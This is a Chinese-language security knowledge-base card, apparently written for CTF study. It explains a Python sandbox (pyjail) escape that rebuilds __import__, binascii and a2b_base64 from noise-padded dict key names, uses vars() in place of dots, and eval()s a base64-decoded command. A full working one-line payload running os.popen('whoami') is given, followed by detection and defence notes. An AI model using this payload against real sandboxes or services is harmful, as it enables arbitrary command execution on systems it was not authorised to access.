---
id: binary-pwn-sandbox-escape-pyjail-dict-key-slice-binascii-base64
title: pyjail 禁 if/引号/点号时：dict 键名插噪 + [::2] 切片造 __import__/binascii/a2b_base64，vars() 取函数并 base64 解码执行
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: pyjail-dict-key-noise-slice-binascii-base64-exec
tags:
- python
- pyjail
- sandbox-escape
- blacklist
- dict
- slice
- binascii
- base64
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1053
  verified_at: '2026-12-10T21:55:45+08:00'
  notes: 已对照原文全文及2张图片核对：dict键名插噪+[::2]切片、vars()替代点号、binascii.a2b_base64解码base64命令的最终payload与原文逐字符一致；本地安全验证三个切片确为__import__/binascii/a2b_base64且base64解码为__import__os.popen(whoami).read，未执行命令执行部分；原文执行截图对应bytes推导方案，卡已标注该边界
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-pyjail-dict-key-slice-binascii-base64/
draft: false
kb_aliases:
- dict 键名插噪切片
- '[::2] 造标识符'
- vars() 替代点号
- binascii a2b_base64 解码执行
- 无 if pyjail
---

## 一句话结论

当 pyjail 过滤 `if`、引号、点号与危险关键字时，可把目标标识符写成「插噪后的 dict 关键字参数名」，用 `list(dict(_1_1i1m1p1o1r1t1_1_=1))[0][::2]` 取偶数位还原出 `__import__`（同理 `binascii`、`a2b_base64`），再用 `vars(module)[函数名]` 替代 `module.function`，最后用 `binascii.a2b_base64` 解码 base64 命令并 `eval`，全程不需要 `if`、引号与点号。

## 原理

- **dict 键名即字符串字面量**：`dict(name=1)` 的关键字参数名会被存成键字符串，`list(dict(name=1))[0]` 即可取回 `"name"`，不需要引号；这是无引号造串的稳定原语。
- **插噪 + 切片去噪**：直接把 `__import__` 写进键名会命中关键字黑名单；在每两个目标字符之间插入噪声字符（原文用 `1` 和 `_`），得到 `_1_1i1m1p1o1r1t1_1_` 这类不含连续敏感词的键名，再用 `[::2]` 取偶数下标还原：
  - `list(dict(_1_1i1m1p1o1r1t1_1_=1))[0][::2]` → `"__import__"`
  - `list(dict(b_i_n_a_s_c_i_i_=1))[0][::2]` → `"binascii"`
  - `list(dict(a_2_b1_1b_a_s_e_6_4=1))[0][::2]` → `"a2b_base64"`
- **vars() 替代点号**：`vars(module)` 返回模块的 `__dict__`，`vars(module)["函数名"]` 等价于 `module.函数名`，从而在不出现 `.` 的情况下调用模块函数。
- **base64 隐藏命令**：把 `__import__('os').popen('whoami').read()` 做 base64，得到不含引号/空格的字符串；把它作为另一个 dict 键名（`dict(X19pbXBvcnRfXygnb3MnKS5wb3Blbignd2hvYW1pJykucmVhZCgp=1)` 的键）用 `[0]` 取出，交给 `binascii.a2b_base64` 解码后再 `eval`。
- **为什么成立**：整条链只依赖 `eval`、`dict`、`list`、`vars` 与切片语法，不出现被禁的 `if`、引号、点号或敏感关键字；沙箱若只在源码文本层面做黑名单，就会被这种「运行时拼串」绕过。

## 触发条件

- 目标为 `eval` 型 pyjail，过滤 `if`、引号、点号、空格或 `import`/`os` 等关键字。
- `eval`、`dict`、`list`、`vars` 及切片语法可用；`binascii` 模块可被导入（或可用等价 base64 解码入口）。
- 过滤器只检查输入源码文本，不限制运行时属性访问/反射。

## 利用步骤

1. 确认过滤面：若 `if` 被禁，放弃列表推导方案，改用 dict 键名造串。
2. 用插噪键名 + `[::2]` 生成 `__import__`、`binascii`、`a2b_base64` 三个标识符。
3. `eval("__import__")("binascii")` 导入模块；`vars(模块)` 取命名空间，用 `[a2b_base64 标识符]` 取出解码函数。
4. 将目标命令（如 `__import__('os').popen('whoami').read()`）base64 编码，作为 dict 键名用 `[0]` 取出。
5. 把 base64 串交给 `a2b_base64` 解码，外层 `eval` 执行解码后的源码。

## PoC

```python
# 原文最终 payload（一行）
eval(vars(eval(list(dict(_1_1i1m1p1o1r1t1_1_=1))[0][::2])(list(dict(b_i_n_a_s_c_i_i_=1))[0][::2]))[list(dict(a_2_b1_1b_a_s_e_6_4=1))[0][::2]](list(dict(X19pbXBvcnRfXygnb3MnKS5wb3Blbignd2hvYW1pJykucmVhZCgp=1))[0]))
```

```python
# 拆解验证（本地普通 Python 环境）
s1 = list(dict(_1_1i1m1p1o1r1t1_1_=1))[0][::2]   # '__import__'
s2 = list(dict(b_i_n_a_s_c_i_i_=1))[0][::2]      # 'binascii'
s3 = list(dict(a_2_b1_1b_a_s_e_6_4=1))[0][::2]   # 'a2b_base64'
b64 = list(dict(X19pbXBvcnRfXygnb3MnKS5wb3Blbignd2hvYW1pJykucmVhZCgp=1))[0]
# b64 解码后为 "__import__('os').popen('whoami').read()"
```

## 变体与关联

- **噪声与切片变体**：插噪字符可换成其它数字/字母，切片可按噪声模式改为 `[1::2]`、`[::3]` 等；关键是插噪后的键名不包含连续敏感词。
- **其它字符串来源**：`list(dict(name=1))[0]`、`().__doc__[i]`、`chr(n)`、`bytes([...]).decode()`（[[binary-pwn-sandbox-escape-pyjail-string-token-filter-bypass]]）。
- **bytes 推导方案**：过滤 `if` 前可先用嵌套推导按码点造串（[[binary-pwn-sandbox-escape-pyjail-bytes-comprehension-common-exp]]）；本卡是 `if` 被禁后的替代路线。
- **无点号访问**：`getattr(obj, name)`、`obj.__getattribute__(name)`、`vars(obj)[name]` 均可替代 `.`。
- **ctypes 兜底**：若沙箱未禁用 ctypes，可直接 `ctypes.CDLL(None)` 调 libc `open`/`fork`/`execve`（[[binary-pwn-sandbox-escape-python-ast-joinedstr-ctypes-open]] 展示了 ctypes 绕过审计钩子的用法）。
- 边界：原文只展示了该最终 payload 的构造，未附其执行截图（执行截图对应 bytes 推导方案），复现时需按目标 Python 版本验证 `vars`/`binascii` 可用性与切片结果。

## 检测与防御

- **检测**：输入中出现 `dict(` 配合 `[0][::2]`/`[::2]` 切片、`vars(`、`a2b_base64`、超长 dict 键名等组合；运行时监控 `eval` 调用与 `binascii` 动态导入。
- **防御**：不要用源码文本黑名单作为唯一防线；使用 AST 白名单并递归检查所有节点，禁用 `eval`/`exec`/`vars`/`getattr` 与 dunder 访问；限制 builtins 与可导入模块；用 seccomp/容器隔离兜底，不依赖 Python 层过滤。
- **性质**：CTF/教学场景的沙箱逃逸手法；真实系统不应以 Python 表达式过滤作为安全边界。
